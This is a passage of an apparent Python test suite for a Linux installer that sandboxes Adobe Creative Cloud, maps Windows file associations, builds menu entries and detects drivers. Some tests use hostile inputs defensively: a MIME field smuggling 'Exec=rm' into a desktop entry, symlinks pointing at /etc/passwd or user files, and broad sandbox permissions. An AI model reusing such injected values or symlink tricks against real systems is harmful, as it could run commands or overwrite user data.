            for other in ({"description": "Adobe Acrobat Reader"}, {"publisher": "Adobes"[:-1] + " de mentira", "description": "x"}, {"publisher": None, "description": None}):
                self.assertNotEqual(windows.routes({**card, **other})[0].id, "adobe")
            import store
            self.assertEqual([r.id for r in store.routes_for(["special:adobe"])][0], "photopea")   # the experimental one goes after the good one
        self.assertIn("special:adobe", [r for x in store.picks("windows") for r in x["refs"]])

    def test_lo_que_le_falta_al_pc_se_dice_antes(self):
        import windows
        self.assertTrue(self.a.vulkan() is None or self.a.vulkan() > (0, 9))
        for has, vk, said in ((False, (1, 3), "AVX2"), (True, (1, 2), "1.3"), (True, (1, 4), None), (True, None, None)):
            with mock.patch.object(self.a, "cpu_has", return_value=has), mock.patch.object(self.a, "vulkan", return_value=vk):
                rs = self.a.routes()
                self.assertEqual(rs[0].level, "manual" if said else "experimental")
                self.assertEqual(rs[1].level, "best" if said else "good")
                for x in ("es", "en"):
                    self.assertEqual(bool(said) and said in rs[0].note[x], bool(said))
        with mock.patch.object(self.a, "free_gb", return_value=12.0):
            self.assertIn("12", self.a.why_not()["en"])
        with mock.patch.object(self.a, "free_gb", return_value=99.0):
            self.assertIsNone(self.a.why_not())
            (self.d / "there").touch()   # somebody installed it without Omninstall: it is theirs
            self.assertIn("LinDobe", self.a.why_not()["es"])

    def test_solo_ve_lo_suyo(self):
        ctx = core.Job(core.T("", ""), [])
        self.a.close_box(ctx)
        o = next(x for x in self.orders() if x.startswith("override"))
        for x in ("--nofilesystem=home", "--nofilesystem=/media", "--nofilesystem=xdg-data/applications ", "--nofilesystem=~/.var/app/other", "--no-talk-name=org.freedesktop.Flatpak", "--nodevice=all --device=dri"):
            self.assertIn(x, o)
        self.assertNotIn("Notifications", o)
        self.assertLess(o.index("--nofilesystem"), o.index("--filesystem=xdg-pictures"))
        for open_door in ("[Context]\nfilesystems=host;\n", "[Context]\nfilesystems=xdg-pictures;\n[Session Bus Policy]\norg.freedesktop.Flatpak=talk\n", "[System Bus Policy]\norg.x=talk\n"):
            (self.d / "gets").write_text(open_door)
            self.assertRaises(core.OmninstallError, self.a.close_box, ctx)

    def test_actualizar_no_abre_nada(self):
        """P50: a newer LinDobe comes in alone; its permissions are cut again, the programs stay and no window opens."""
        self.install()
        old = core.Registry.all()[self.a.APP]
        self.assertEqual(old["source"], {"ref": "special:adobe", "mark": "v1", "route": "adobe"})
        job, opened = self.install(renew=True)
        now = core.Registry.all()[self.a.APP]
        self.assertFalse(opened.called)
        self.assertEqual({k: now[k] for k in ("programs", "paths", "launch")}, {k: old[k] for k in ("programs", "paths", "launch")})
        self.assertEqual(sum(o.startswith("override") for o in self.orders()) % 2, 0)

    def test_como_un_programa_mas_y_se_quita_entero(self):
        import linux
        import uninstaller
        job, opened = self.install()
        o = self.orders()
        order = [next(i for i, x in enumerate(o) if x.startswith(k)) for k in ("install --user", "override", "run --user --command=lindobe " + self.a.ID + " setup")]
        self.assertEqual(order, sorted(order))   # its permissions are cut before it runs for the first time
        self.assertEqual(opened.call_args[0][0][1:], ["adobe"])
        e = core.Registry.all()[self.a.APP]
        self.assertEqual((e["name"], e["kind"], e["version"], len(e["programs"])), ("Adobe Creative Cloud", "flatpak", "v1", 1))
        menu = lambda n: core.MENU / f"omninstall-{n}.desktop"
        cloud = menu(core.slug(self.a.APP))
        argv, _ = uninstaller.exec_argv(uninstaller.read_desktop(cloud))
        self.assertIn("adobe", " ".join(argv))
        line = cloud.read_text().split("Exec=")[1].splitlines()[0].replace("\\\\", "\\")   # as a menu reads it
        gone = [x.replace("\\$", "$").replace(core.own_command(), "/no/existe") for x in shlex.split(line)]
        subprocess.run(gone, check=True, timeout=30)   # Omninstall left and the apps stayed: it opens all the same
        self.assertEqual(self.orders()[-1], f"run --user --command=python3 {self.a.ID} {self.a.OPENER} run {self.a.SETUP}")
        # Creative Cloud installs two programs, and one of them again a year later
        old, ill = self.program("Adobe Photoshop 2025/Photoshop.exe"), self.program("Adobe Illustrator 2026/Support Files/Contents/Windows/Illustrator.exe")
        self.program("Adobe Photoshop 2026/Photoshop.exe")
        self.a.menu()
        ps = menu("adobe.photoshop").read_text()
        self.assertIn("Name=Adobe Photoshop 2026\n", ps)
        argv = shlex.split(ps.split("Exec=")[1].splitlines()[0].replace("\\\\", "\\"))   # as a menu reads it
        self.assertEqual(argv[:8], ["flatpak", "run", "--user", "--file-forwarding", "--command=python3", self.a.ID, str(self.a.OPENER), "photoshop"])
        self.assertEqual(argv[8], "C:\\Program Files\\Adobe\\Adobe Photoshop 2026\\Photoshop.exe")
        self.assertRegex(ps, r"Exec=.* @@ %F @@\n")
        self.assertIn("image/png", ps)
        self.assertIn("[Desktop Action remove]", ps)
        self.assertIn(self.a.APP, ps.split("[Desktop Action remove]")[1])
        self.assertEqual([p["name"] for p in core.Registry.all()[self.a.APP]["programs"]], ["Adobe Creative Cloud", "Adobe Photoshop 2026", "Adobe Illustrator 2026"])
        before = menu("adobe.photoshop").stat().st_mtime_ns
        self.a.menu()
        self.assertEqual(menu("adobe.photoshop").stat().st_mtime_ns, before)   # nothing new: nothing is written
        # before it is removed: it is found by any of them, and all that leave with it are said
        it = next(x for x in uninstaller.omninstall_items(core.Registry.all(), []) if x["id"] == "omninstall:" + self.a.APP)
        with mock.patch.object(uninstaller, "find", lambda i: it), mock.patch.object(uninstaller, "inventory", lambda *a: {"omninstall": [it], "pc": []}):
            self.assertEqual(uninstaller.preview(it["id"])["goes"], ["Adobe Creative Cloud", "Adobe Photoshop 2026", "Adobe Illustrator 2026"])
        ill.unlink()
        self.a.menu()
        self.assertFalse(menu("adobe.illustrator").exists())
        n = len(self.orders())
        self.install()
        self.assertFalse([x for x in self.orders()[n:] if x.startswith("install") or x.endswith("setup")])   # the same version: neither downloaded nor prepared again
        self.assertTrue(menu("adobe.photoshop").exists())
        # and out
        (self.a.PREFIX / "drive_c/mine.psd").write_text("x")
        for s in linux.uninstall(core.Registry.all()[self.a.APP]):
            s.fn(job)
        self.assertNotIn(self.a.APP, core.Registry.all())
        self.assertFalse([*core.MENU.glob("omninstall-adobe*"), *core.MENU.glob("*LinDobe*"), *core.TYPES.glob("*adobe*")])
        self.assertFalse(self.a.BOX.exists() or old.exists())
        self.assertTrue(list((core.HOME / ".local/share/Trash/files").glob(self.a.ID + "*/data/lindobe/prefix/drive_c/mine.psd")))
        self.assertIn(f"override --user --reset {self.a.ID}", self.orders())

    def test_un_enlace_dejado_en_la_caja_no_lleva_fuera(self):
        """What runs in the box can write in it: a link in the place of Omninstall's files made it write over a file of the person's."""
        self.install()
        mine, away = self.d / "mine.txt", self.d / "away"
        mine.write_bytes(b"\xff mine")
        away.mkdir()
        for f in (self.a.OPENER, self.a.SETUP):
            f.unlink()
            f.symlink_to(mine)
        self.a.menu()
        self.assertEqual((self.a.OPENER.is_symlink(), self.a.OPENER.read_text()), (False, self.a.OPEN))
        self.install()
        self.assertEqual((self.a.SETUP.is_symlink(), self.a.SETUP.read_bytes()[:2]), (False, b"MZ"))
        self.a.OPENER.write_bytes(b"\xff")   # damaged: it is written again
        self.a.menu()
        self.assertEqual(self.a.OPENER.read_text(), self.a.OPEN)
        data = self.a.OPENER.parent   # and the whole folder
        data.rename(self.a.BOX / "was")
        data.symlink_to(away)
        self.assertRaises(core.OmninstallError, self.a.menu)
        import server
        self.assertIn(self.a.APP, [e["id"] for e in server.api_apps(None, {})["apps"]])   # it still comes out in the list, to remove it
        self.assertRaises(core.OmninstallError, self.install)
        self.assertEqual((mine.read_bytes(), [*away.iterdir()]), (b"\xff mine", []))

    def test_si_falla_no_queda_nada(self):
        with mock.patch.object(self.a, "close_box", side_effect=core.OmninstallError("x", "x")), mock.patch.object(core.Registry, "put", side_effect=AssertionError):
            with mock.patch.object(self.a, "clear", wraps=self.a.clear) as clear:
                try:
                    self.install()
                except core.OmninstallError:
                    pass
        self.assertFalse(clear.called)   # it is the job that takes it back
        job = core.Job(core.T("", ""), [core.Step(core.T("", ""), fn=lambda ctx: (ctx.undo.append(lambda: self.a.clear(ctx)), 1 / 0))])
        self.a.BOX.mkdir(parents=True, exist_ok=True)
        job.execute()
        self.assertFalse(self.a.BOX.exists() or (self.d / "there").exists())

    def test_mientras_esta_abierto_mira_que_hay_nuevo(self):
        self.install()
        looks = iter([self.a.ID, "", ""])
        with mock.patch.object(self.a, "LOOK", 0), mock.patch.object(self.a, "menu") as menu, mock.patch.object(self.a, "out", side_effect=lambda *a, **k: next(looks)):
            self.assertEqual(load_cli().cmd_adobe([]), 0)
        self.assertTrue(menu.called)
        self.assertIn(f"run --user --command=python3 {self.a.ID} {self.a.OPENER} run {self.a.SETUP}", self.orders())
        self.program(self.a.CLOUD)
        with mock.patch.object(self.a, "LOOK", 0), mock.patch.object(self.a, "out", return_value=""):
            self.a.open_cloud()
        self.assertEqual(self.orders()[-1], f"run --user --command=python3 {self.a.ID} {self.a.OPENER} cc C:\\Program Files\\Adobe\\Adobe Creative Cloud\\ACC\\Creative Cloud.exe")

    XLIB = """import json, os
class X: AnyPropertyType = 0
class Win:
    def __init__(self, cls=None, state=None, inside=()): self.cls, self.state, self.children = cls, state, [Win(*w) for w in inside]
    def get_wm_class(self): return self.cls and (self.cls, self.cls)
    def get_full_property(self, *a): return None if self.state is None else type("P", (), {"value": [self.state]})
    def query_tree(self): return self
class display:
    @staticmethod
    def Display():
        tree = json.loads(os.environ["TREE"])   # a broken one: there is no screen to ask
        return type("D", (), {"intern_atom": lambda s, n: 1, "screen": lambda s: type("S", (), {"root": Win(inside=tree)})})()
"""

    def test_otro_documento_no_cierra_lo_que_esta_abierto(self):
        """LinDobe ended by force a program whose window was in plain sight (seen in GitHub Actions, and with it what was not saved)."""
        (self.d / "Xlib.py").write_text(self.XLIB)
        (self.d / "open.py").write_text(self.a.OPEN)
        (self.d / "lindobe").write_text('#!/bin/sh\n[ "$1 $2" = "pipe tasklist" ] && { printf "%s" "$TASKS"; exit; }\necho "$1|$2|$3"\n')
        (self.d / "lindobe").chmod(0o755)
        exe, cloud = "C:\\Program Files\\Adobe\\Adobe Photoshop 2026\\Photoshop.exe", "C:\\ACC\\Creative Cloud.exe"
        up = "explorer.exe  38\r\nPhotoshop.exe  120\r\nCreative Cloud.exe  90\r\n"
        framed, small, hidden = [[None, None, [["photoshop.exe", 1]]]], [["photoshop.exe", 3]], [["photoshop.exe", None], ["other.exe", 1]]
        for what, cmd, path, tasks, tree, kept in (
                ("closed", "photoshop", exe, "explorer.exe  38\r\n", framed, False), ("in the frame of the desktop", "photoshop", exe, up, framed, True),
                ("minimized", "photoshop", exe, up, small, True), ("stuck closing", "photoshop", exe, up, hidden, False),
                ("the screen does not answer", "photoshop", exe, up, None, True), ("Creative Cloud installing with its window closed", "cc", cloud, up, [], True),
                ("Creative Cloud closed", "cc", cloud, "", [], False), ("Adobe's installer", "run", "/x/Set-Up.exe", up, [], True)):
            with self.subTest(what):
                r = subprocess.run([sys.executable, "-B", str(self.d / "open.py"), cmd, path, "/a b.psd"], env={**os.environ, "PYTHONPATH": str(self.d), "TASKS": tasks, "TREE": json.dumps(tree)},
                                   stdout=subprocess.PIPE, universal_newlines=True, check=True, timeout=30)
                self.assertEqual(r.stdout.strip(), f"run|{path}|/a b.psd" if kept else f"{cmd}|/a b.psd|")


class TestComoDelSistema(unittest.TestCase):
    """An app from another system is one more of this one: «Open with», its links, its icon, and «Uninstall…» on its menu entry."""
    REG = """WINE REGISTRY Version 2
[Software\\\\Classes\\\\.psd] 1700000000
@="Foto.Image"
"Content Type"="image/x-psd"

[Software\\\\Classes\\\\.flp\\\\OpenWithProgids] 1
"Foto.Image"=""

[Software\\\\Classes\\\\.txt] 1
@="Foto.Image"

[Software\\\\Classes\\\\.log] 1
@="Foto.Image"

[Software\\\\Classes\\\\.dll] 1
@="dllfile"

[Software\\\\Classes\\\\Foto.Image\\\\shell\\\\open\\\\command] 1
@="\\"C:\\\\Program Files\\\\Foto\\\\foto.exe\\" \\"%1\\""

[Software\\\\Classes\\\\fotolink] 1
"URL Protocol"=""

[Software\\\\Classes\\\\fotolink\\\\shell\\\\open\\\\command] 1
@="\\"C:\\\\Program Files\\\\Foto\\\\foto.exe\\" --uri \\"%1\\""

[Software\\\\Classes\\\\http] 1
"URL Protocol"=""

[Software\\\\Classes\\\\http\\\\shell\\\\open\\\\command] 1
@="\\"C:\\\\Program Files\\\\Foto\\\\foto.exe\\" \\"%1\\""
"""
    USER = """WINE REGISTRY Version 2
[Software\\\\Foto\\\\Capabilities\\\\FileAssociations] 1
".jpg"="Foto.Image"
"""

    def setUp(self):
        import windows
        self.w = windows
        self.d, self.saved = Path(tempfile.mkdtemp(dir=TMP)), core.Registry.all()
        set_registry({})
        self.addCleanup(shutil.rmtree, self.d, True)
        self.addCleanup(set_registry, self.saved)
        self.sys, self.conf, self.mime = self.d / "sistema", self.d / "conf", self.d / "propio/mime"
        (self.sys / "applications").mkdir(parents=True)
        (self.sys / "mime").mkdir()
        self.conf.mkdir()
        for n in ("fotos", "editor"):
            (self.sys / f"applications/{n}.desktop").write_text(f"[Desktop Entry]\nType=Application\nName={n}\nExec={n} %f\n")
        (self.sys / "applications/mimeinfo.cache").write_text("[MIME Cache]\nimage/jpeg=ya-no-esta.desktop;fotos.desktop;\ntext/plain=editor.desktop;\n")
        (self.sys / "mime/globs2").write_text("# x\n50:image/jpeg:*.jpg\n50:image/vnd.adobe.photoshop:*.psd\n50:text/plain:*.txt\n50:text/x-log:*.log\n")
        (self.sys / "mime/subclasses").write_text("text/x-log text/plain\n")
        env = unittest.mock.patch.dict(os.environ, {"XDG_DATA_DIRS": str(self.sys), "XDG_CONFIG_HOME": str(self.conf), "XDG_CONFIG_DIRS": str(self.d / "nada"), "XDG_CURRENT_DESKTOP": "X-Cinnamon"})
        for x in (env, unittest.mock.patch.object(core, "TYPES", self.mime / "packages"), unittest.mock.patch.object(windows, "TYPES", self.mime / "packages"), unittest.mock.patch.object(core, "_GLOBS", {})):
            x.start()
            self.addCleanup(x.stop)
        shutil.rmtree(core.MENU, True)
        self.addCleanup(shutil.rmtree, core.MENU, True)

    def app(self):
        prefix = self.d / "windows/foto/pfx"
        exe = prefix / "drive_c/Program Files/Foto/foto.exe"
        exe.parent.mkdir(parents=True, exist_ok=True)
        make_pe(exe)
        (prefix / "dosdevices").mkdir(exist_ok=True)
        for k, to in (("c:", "../drive_c"), ("z:", "/")):
            if not (prefix / "dosdevices" / k).is_symlink():
                (prefix / "dosdevices" / k).symlink_to(to)
        (prefix / "system.reg").write_text(self.REG)
        (prefix / "user.reg").write_text(self.USER)
        return prefix, exe

    def key(self, f, k):
        return core._group(f, "Desktop Entry").get(k, [])

    def test_lo_que_abre_un_programa_de_windows(self):
        prefix, exe = self.app()
        files, links = self.w.opens(prefix)
        self.assertEqual(files, {"foto.exe": {"psd", "flp", "txt", "log", "jpg"}})
        self.assertEqual(links, {"fotolink": (str(exe), ["--uri"])})   # the web is the browser's

    @unittest.skipUnless(shutil.which("update-mime-database"), "sin shared-mime-info")
    def test_un_acceso_con_argumentos_tambien_abre_sus_documentos(self):
        """Seen in GitHub Actions: with «--profile "My Work"» in its shortcut, the program was not offered for its own files."""
        prefix, exe = self.app()
        put = lambda *items: self.w.register(Ctx(), "foto", "Foto", prefix, "/x/wine", list(items))
        put(("Foto", str(exe), ["--profile", "My Work"]), ("Foto a prueba de fallos", str(exe), ["--safe"]))
        entry, files = core.MENU / "omninstall-foto.desktop", core.MENU / "omninstall-foto-files.desktop"
        self.assertEqual((self.key(entry, "MimeType"), self.key(entry, "NoDisplay")), ([], []))
        self.assertIn("application/x-omninstall-flp", self.key(files, "MimeType"))
        self.assertEqual(self.key(files, "NoDisplay"), ["true"])
        self.assertRegex(files.read_text(), r"Exec=.*foto\.exe\"? -- %f\n")
        self.assertNotIn("My Work", files.read_text())
        self.assertEqual(len(list(core.MENU.glob("*-files.desktop"))), 1)
        self.assertIn(str(files), core.Registry.all()["foto"]["paths"])   # it leaves with the app
        put(("Foto", str(exe), []), ("Foto a prueba de fallos", str(exe), ["--safe"]))
        self.assertFalse(files.exists())   # the ordinary shortcut takes them now
        self.assertTrue(self.key(entry, "MimeType"))

    @unittest.skipUnless(shutil.which("xdg-mime") and shutil.which("update-mime-database"), "sin xdg-utils o shared-mime-info")
    def test_abrir_con_sin_quitarle_el_sitio_a_nadie(self):
        prefix, exe = self.app()
        self.w.register(Ctx(), "foto", "Foto", prefix, "/x/wine", [("Foto", str(exe), [])])
        f = core.MENU / "omninstall-foto.desktop"
        self.assertEqual(set(self.key(f, "MimeType")), {"application/x-omninstall-flp", "image/jpeg", "text/x-log", "image/vnd.adobe.photoshop", "text/plain"})
        said = core._group(self.conf / "mimeapps.list", "Default Applications")
        self.assertEqual({k: v[0] for k, v in said.items()}, {"image/jpeg": "fotos.desktop", "text/plain": "editor.desktop", "text/x-log": "editor.desktop"})   # what opened them still does
        self.assertIn("*.flp", (self.mime / "packages/omninstall-foto.xml").read_text())
        link = core.MENU / "omninstall-foto-fotolink-links.desktop"
        self.assertEqual((self.key(link, "MimeType"), self.key(link, "NoDisplay")), (["x-scheme-handler/fotolink"], ["true"]))
        self.assertTrue(self.key(link, "Exec")[0].endswith("--uri -- %u"))
        self.assertNotIn("Actions=", link.read_text())
        paths = core.Registry.all()["foto"]["paths"]
        self.assertTrue({str(f), str(link), str(self.mime / "packages/omninstall-foto.xml")} <= set(paths))
        core.refresh_menu()
        self.assertIn("application/x-omninstall-flp:*.flp", (self.mime / "globs2").read_text())
        # the version after no longer opens .flp: nothing of the old one is left
        (prefix / "system.reg").write_text(self.REG.replace(".flp", ".psd").replace("fotolink", "otro"))
        self.w.register(Ctx(), "foto", "Foto", prefix, "/x/wine", [("Foto", str(exe), [])])
        self.assertEqual((link.exists(), self.mime.exists()), (False, False))   # as if no app had ever brought a type

    def test_un_tipo_con_dos_nombres(self):
        """P53: File Roller is chosen for application/x-rar and WinRAR says application/vnd.rar, which is the same: it was taken for a type nobody
        had chosen a program for, and what opens .rar files changed hands."""
        (self.sys / "mime/aliases").write_text("application/x-rar application/vnd.rar\napplication/x-zip application/zip\n")
        for who in ("archivador", "otro"):
            (self.sys / f"applications/{who}.desktop").write_text("[Desktop Entry]\nType=Application\nName=x\nExec=x %f\n")
        (self.sys / "applications/mimeapps.list").write_text("[Default Applications]\napplication/x-rar=archivador.desktop\n")
        with open(self.sys / "applications/mimeinfo.cache", "a", encoding="utf-8") as f:
            f.write("application/vnd.rar=otro.desktop;\napplication/x-zip=otro.desktop;\n")
        self.assertEqual(core.by_chance(["application/vnd.rar", "application/x-rar"]), {})
        self.assertEqual(core.by_chance(["application/zip", "application/x-zip"]), {"application/zip": "otro.desktop", "application/x-zip": "otro.desktop"})

    def test_si_no_se_puede_guardar_quien_lo_abre(self):
        """Without xdg-mime (or if it fails) the types that somebody opens today are left alone."""
        with unittest.mock.patch.object(core, "quietly", side_effect=OSError("no")):
            self.assertEqual(core.keep_openers("omninstall-x.desktop", ["image/jpeg", "image/vnd.adobe.photoshop", "text/plain"]), ["image/vnd.adobe.photoshop"])
        (self.conf / "mimeapps.list").write_text("[Default Applications]\nimage/jpeg=fotos.desktop\ntext/plain=editor.desktop\n")   # already chosen: nothing to save
        with unittest.mock.patch.object(core, "quietly", side_effect=AssertionError):
            self.assertEqual(core.keep_openers("omninstall-x.desktop", ["image/jpeg"]), ["image/jpeg"])

    def test_tipos_raros_no_entran_en_el_menu(self):
        with unittest.mock.patch.object(core, "keep_openers", lambda f, t: t):
            f = core.desktop_entry("raro", "Raro", ["/x"], mime="image/png;a b/c;text/x\nExec=rm;application/octet-stream;image/png;", field="%f")
            self.assertEqual(self.key(f, "MimeType"), ["image/png"])
            self.assertEqual(self.key(core.desktop_entry("raro", "Raro", ["/x"], mime="image/png"), "MimeType"), [])   # it takes no document

    def test_desinstalar_desde_el_menu(self):
        f = core.desktop_entry("foto", "Foto", ["/x"])
        core.Registry.put("foto", name="Foto", kind="tar", paths=[str(f)])
        s = f.read_text()
        self.assertEqual(self.key(f, "Actions"), ["remove"])
        act = core._group(f, "Desktop Action remove")
        self.assertEqual((act["Name"], act["Name[es]"]), (["Uninstall with Omninstall…"], ["Desinstalar con Omninstall…"]))
        self.assertTrue(act["Exec"][0].endswith("bin/omninstall remove --window foto") or act["Exec"][0].endswith('bin/omninstall" remove --window foto'), act["Exec"])
        core.uninstall_actions(False)
        self.assertNotIn("remove", f.read_text())
        core.uninstall_actions(True)
        core.uninstall_actions(True)
        self.assertEqual(f.read_text(), s)
        cli = load_cli()
        with unittest.mock.patch.object(cli, "cmd_gui") as gui:
            cli.cmd_remove(["--window", "foto"])
        gui.assert_called_once_with(remove="omninstall:foto")
        if shutil.which("desktop-file-validate"):
            r = subprocess.run(["desktop-file-validate", str(f)], capture_output=True, text=True)
            self.assertEqual(r.returncode, 0, r.stdout)

    def test_el_documento_con_su_nombre_de_windows(self):
        """«/home/me/a.psd» is an option to a Windows program: many said «file not found» or opened empty."""
        import jail
        prefix, _exe = self.app()
        doc = self.d / "carta ñ.txt"
        self.assertEqual(jail.as_windows(str(prefix), str(doc)), "Z:" + str(doc).replace("/", "\\"))
        self.assertEqual(jail.as_windows(str(prefix), "/tmp/a:b.txt"), "/tmp/a:b.txt")       # a name Windows cannot write
        (prefix / "dosdevices/z:").unlink()
        self.assertEqual(jail.as_windows(str(prefix), str(doc)), str(doc))

    def test_appimage_dice_lo_que_abre(self):
        import linux
        f = self.d / "Nota.AppImage"
        f.write_bytes(b"\x7fELF" + b"\0" * 60)

        class Unpacks(Runs):
            def run(self, argv, **k):
                if "unsquashfs" in str(argv[0]):
                    meta = Path(str(argv[argv.index("-d") + 1]))
                    meta.mkdir()
                    (meta / "nota.desktop").write_text("[Desktop Entry]\nName=Nota\nExec=nota %F\nMimeType=application/x-nota;image/jpeg;\n")
                return super().run(argv, **k)
        with unittest.mock.patch.object(linux.F, "elf_info", lambda p: {"end": 64}), unittest.mock.patch.object(linux, "which", lambda *a: "/usr/bin/" + a[0]), \
                unittest.mock.patch.object(core, "keep_openers", lambda f, t: t):
            linux.appimage_steps({"name": "Nota", "path": str(f), "version": "1", "kind": "appimage"})[0].fn(Unpacks())
        self.assertEqual(self.key(core.MENU / "omninstall-nota.desktop", "MimeType"), ["application/x-nota", "image/jpeg"])

    def test_app_de_mac_que_viene_en_un_pkg(self):
        """A .pkg left its app inside macOS and nowhere else: now it is in the menu, with its icon, and leaves with it."""
        import apple
        prefix, base, png = self.d / "prefijo", self.d / "base", b"\x89PNG\r\n\x1a\n" + b"a" * 40
        (base / "Applications").mkdir(parents=True)
        (prefix / "Applications").mkdir(parents=True)

        class Installs(Runs):
            def run(self, argv, **k):
                if "installer" in argv:
                    app = prefix / "Applications/Mi Foto.app/Contents"
                    for n in ("MacOS", "Resources"):
                        (app / n).mkdir(parents=True)
                    (app / "MacOS/foto").write_bytes(b"x")
                    (app / "Resources/AppIcon.icns").write_bytes(b"icns" + struct.pack(">I", 16 + len(png)) + b"ic07" + struct.pack(">I", 8 + len(png)) + png)
                    with open(app / "Info.plist", "wb") as f:
                        plistlib.dump({"CFBundleExecutable": "foto"}, f)
                    (prefix / "Applications/Vacia.app").mkdir()
                return super().run(argv, **k)
        (self.d / "f.pkg").write_bytes(b"x")
        ctx = Installs()
        with unittest.mock.patch.object(apple, "PREFIX", prefix), unittest.mock.patch.object(apple, "LOWER", base):
            apple.darling_steps({"name": "Foto", "kind": "macpkg", "path": str(self.d / "f.pkg"), "version": "1"})[-1].fn(ctx)
            e = core.Registry.all()["mac.foto"]
            self.assertEqual(e["launch"], ["darling", "shell", "/Applications/Mi Foto.app/Contents/MacOS/foto"])
            self.assertEqual((ctx.result["message"]["en"], Path(e["icon"]).read_bytes()), ("Foto is now in your menu.", png))
            menu = core.MENU / "omninstall-mac.foto.desktop"
            self.assertEqual(self.key(menu, "Name"), ["Mi Foto"])
            for step in apple.uninstall({**e, "id": "mac.foto"})[1:]:
                step.fn(ctx)
            self.assertEqual((menu.exists(), Path(e["icon"]).exists(), os.listdir(prefix / "Applications")), (False, False, []))

    def test_icono_de_una_app_de_mac(self):
        import apple
        app, png = self.d / "Hola.app", b"\x89PNG\r\n\x1a\n"
        (app / "Contents/Resources").mkdir(parents=True)
        with open(app / "Contents/Info.plist", "wb") as f:
            plistlib.dump({"CFBundleIconFile": "Hola"}, f)
        block = lambda k, d: k + struct.pack(">I", len(d) + 8) + d   # noqa: E731
        body = block(b"ic07", png + b"a" * 40) + block(b"is32", b"x" * 90) + block(b"ic09", png + b"b" * 80)
        icns = app / "Contents/Resources/Hola.icns"
        icns.write_bytes(block(b"icns", body))
        self.assertEqual(apple.mac_icon(app), png + b"b" * 80)
        for bad in (b"", b"icns\0\0\0\x10ic07\0\0\0\0", b"PK\3\4", icns.read_bytes()[:12]):
            icns.write_bytes(bad)
            self.assertIsNone(apple.mac_icon(app))
        icns.unlink()
        icns.symlink_to("/etc/passwd")      # an app cannot point at a file of yours
        self.assertIsNone(apple.mac_icon(app))


class TestDrivers(unittest.TestCase):
    """The drivers of a made-up PC: a folder that looks like /sys, and programs that answer what each case needs."""
    def setUp(self):
        self.d = Path(tempfile.mkdtemp(dir=TMP))
        self.addCleanup(shutil.rmtree, self.d, True)
        for k in ("SYS", "PROC", "MODULES", "DKMS", "BOOT", "LVFS"):
            (self.d / k).mkdir()
            self.put(drivers, k, self.d / k)
        self.put(drivers, "LISTS", [self.d / "ids"])
        self.put(drivers, "uname", lambda: "6.8.0-10-generic")
        self.put(drivers, "autostart", lambda: self.d / "autostart/omninstall-drivers.desktop")
        for k in ("_info", "_owners"):
            self.put(drivers, k, {})
        self.put(drivers, "_news", {"at": 0, "stamp": None, "data": None})
        self.put(drivers, "stamp", lambda: 1)
        self.sys = self.d / "SYS"
        (self.d / "PROC/stat").write_text("cpu 1 2\nbtime 1000\n")
        (self.d / "PROC/cpuinfo").write_text("vendor_id : GenuineIntel\nmicrocode : 0x21\n")
        self.answers = {"modinfo": {}, "modprobe": {}, "journalctl": "", "udevadm": "", "ubuntu-drivers": "", "fwupdmgr": {}}
        self.put(drivers, "out", self.program)
        self.put(drivers, "which", lambda *n: next((x for x in n if self.answers.get(x)), None))
        self.pm = system.PM("apt")
        self.have = {"linux-firmware": "1", "libgl1-mesa-dri": "25", "intel-microcode": "3"}
        self.pm.installed, self.pm.version = lambda p: p in self.have, lambda p: self.have.get(p, "")
        self.pm.owner = lambda path: {"/usr/src/nvidia-470.1/dkms.conf": "nvidia-dkms-470"}.get(path)
        self.pm.held, self.pm.newer = set, dict
        self.put(drivers, "pm", lambda: self.pm)
        self.put(drivers, "checked_at", time.time)
        self.asked = []

    def put(self, where, name, value):
        p = unittest.mock.patch.object(where, name, value)
        p.start()
        self.addCleanup(p.stop)

    def program(self, argv, timeout=8, fail="", ok=(0,), **k):
        name = os.path.basename(argv[0])
        if name == "apt-get":
            self.asked.append(argv)
            return "" if not getattr(self, "stuck", None) or not set(self.stuck) & set(argv) else fail
        a = self.answers.get(name, "")
        return a.get(argv[-1] if name in ("modinfo", "modprobe") else argv[1], fail) if isinstance(a, dict) else a

    def device(self, bus, name, driver=None, module=None, parent=None, **files):
        real = (parent or self.sys / "devices") / name
        real.mkdir(parents=True)
        for k, v in files.items():
            (real / k).write_text(v + "\n")
        for d in (self.sys / f"bus/{bus}/devices", self.sys / f"bus/{bus}/drivers"):
            d.mkdir(parents=True, exist_ok=True)
        (real / "subsystem").symlink_to(self.sys / "bus" / bus)
        (self.sys / f"bus/{bus}/devices" / name).symlink_to(real)
        if driver:
            self.drive(real, bus, driver, module)
        return real

    def drive(self, real, bus, driver, module=None):
        d = self.sys / f"bus/{bus}/drivers/{driver}"
        d.mkdir(parents=True, exist_ok=True)
        (real / "driver").symlink_to(d)
        if module:
            m = self.sys / "module" / module
            m.mkdir(parents=True, exist_ok=True)
            if not (d / "module").exists():
                (d / "module").symlink_to(m)

    def does(self, cls, name, real, *inside):
        x = self.sys / "class" / cls / name
        x.mkdir(parents=True)
        (x / "device").symlink_to(real)
        for i in inside:
            (x / i).mkdir()

    def pci(self, slot, cls, ids, driver=None, module=None):
        v, d = ids.split(":")
        return self.device("pci", "0000:" + slot, driver, module, **{"class": f"0x{cls}00", "vendor": "0x" + v, "device": "0x" + d, "modalias": f"pci:v{v}d{d}"})

    def usb(self, name, faces, product="Cosa", ids="1234:5678"):
        v, p = ids.split(":")
        real = self.device("usb", name, "usb", idVendor=v, idProduct=p, product=product, bDeviceClass="00", serial="SECRETO123")
        for i, (cls, driver) in enumerate(faces):
            c = (cls + "0000")[:6]
            self.device("usb", f"{name}:1.{i}", driver, driver, real, bInterfaceClass=c[:2], bInterfaceSubClass=c[2:4], bInterfaceProtocol=c[4:], modalias=f"usb:ic{c}")
        return real

    def seen(self):
        return {d["id"].partition(":")[2]: d for d in drivers.devices()}

    def nvidia(self):
        self.answers["modinfo"]["nvidia"] = "filename:       /lib/modules/6.8.0-10-generic/updates/dkms/nvidia.ko.zst\nversion:        470.1\nlicense:        NVIDIA\nsrcversion:     NUEVA\n"
        r = self.pci("01:00.0", "0302", "10de:1292", "nvidia", "nvidia")
        (self.sys / "module/nvidia/taint").write_text("POE\n")
        (self.sys / "module/nvidia/version").write_text("470.1\n")
        b = self.d / "DKMS/nvidia/470.1/6.8.0-10-generic/x86_64/module"
        b.mkdir(parents=True)
        (b / "nvidia.ko.zst").touch()
        return r

    # --- what each device uses
    def test_de_quien_es_cada_driver(self):
        self.answers["modinfo"]["r8169"] = "filename:       /lib/modules/6.8.0-10-generic/kernel/drivers/net/r8169.ko.zst\nintree:         Y\nlicense:        GPL\n"
